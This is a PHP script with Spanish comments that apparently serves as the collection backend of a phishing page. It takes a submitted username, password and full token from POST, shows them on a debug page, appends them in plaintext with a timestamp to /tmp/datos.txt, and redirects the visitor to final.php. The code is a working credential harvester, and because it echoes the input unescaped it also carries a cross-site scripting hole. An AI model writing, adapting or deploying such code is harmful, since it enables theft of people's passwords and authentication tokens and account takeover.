<?php
session_start();

// Mostrar errores en pantalla para ver qué falla
ini_set('display_errors', 1);
error_reporting(E_ALL);

echo "<h3>Depuración de Datos Recibidos:</h3>";

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = isset($_POST['usr']) ? $_POST['usr'] : (isset($_SESSION['usuario']) ? $_SESSION['usuario'] : 'No en sesión');
    $clave = isset($_POST['pwd']) ? $_POST['pwd'] : (isset($_SESSION['clave']) ? $_SESSION['clave'] : 'No en sesión');
    $token = isset($_POST['token_completo']) ? $_POST['token_completo'] : 'Token vacío';

    echo "<p><b>Usuario:</b> $usuario</p>";
    echo "<p><b>Clave:</b> $clave</p>";
    echo "<p><b>Token:</b> $token</p>";

    $registro = "Fecha: " . date("Y-m-d H:i:s") . " | Usuario: " . $usuario . " | Clave: " . $clave . " | Token: " . $token . "\n";

    // Intentar escribir en /tmp
    $resultado = @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
    
    if ($resultado !== false) {
        echo "<p style='color:green;'><b>¡Escritura en /tmp exitosa!</b> Bytes escritos: $resultado</p>";
    } else {
        echo "<p style='color:red;'><b>Error:</b> No se pudo escribir en /tmp/datos.txt</p>";
    }

    echo "<p><i>Redirigiendo en 5 segundos...</i></p>";
    header("Refresh: 5; URL=final.php");
    exit();
} else {
    echo "<p style='color:red;'>No se recibieron datos por POST. <a href='index.php'>Volver al inicio</a></p>";
}
?>
